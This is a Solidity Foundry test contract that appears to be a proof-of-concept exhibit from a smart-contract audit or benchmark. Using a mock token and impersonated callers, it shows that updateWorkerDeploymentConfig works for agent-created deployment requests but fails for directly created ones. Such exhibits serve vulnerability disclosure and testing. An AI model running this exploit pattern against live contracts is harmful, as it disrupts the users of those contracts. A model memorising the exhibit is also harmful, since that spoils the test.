// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_293_L07_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        (bytes32 controlProject, bytes32 controlReq) = _createControlRequest();
        _pickup(controlProject, controlReq);

        vm.startPrank(USER);
        bool okBefore = _probe(
            "updateWorkerDeploymentConfig",
            address(blueprint),
            _updateData(controlProject, controlReq)
        );
        vm.stopPrank();
        assertTrue(okBefore, "control update failed");

        (bytes32 directProject, bytes32 directReq) = _createDirectRequest();
        _pickup(directProject, directReq);

        vm.startPrank(USER);
        bool okAfter = _probe(
            "updateWorkerDeploymentConfig",
            address(blueprint),
            _updateData(directProject, directReq)
        );
        vm.stopPrank();
        assertFalse(okAfter, "operation still works");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createControlRequest() private returns (bytes32 project, bytes32 req) {
        project = keccak256("control-project");
        vm.prank(USER);
        blueprint.createAgentWithToken(project, "proposal", address(0), "url", address(mockToken));
        req = blueprint.getLatestDeploymentRequestID(USER);
    }

    function _createDirectRequest() private returns (bytes32 project, bytes32 req) {
        project = keccak256("direct-project");
        vm.prank(USER);
        blueprint.createProjectIDAndDeploymentRequest(project, "proposal", "url");
        req = blueprint.getLatestDeploymentRequestID(USER);
    }

    function _pickup(bytes32 project, bytes32 req) private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(project, req);
    }

    function _updateData(bytes32 project, bytes32 req) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            project,
            req,
            "config"
        );
    }
}
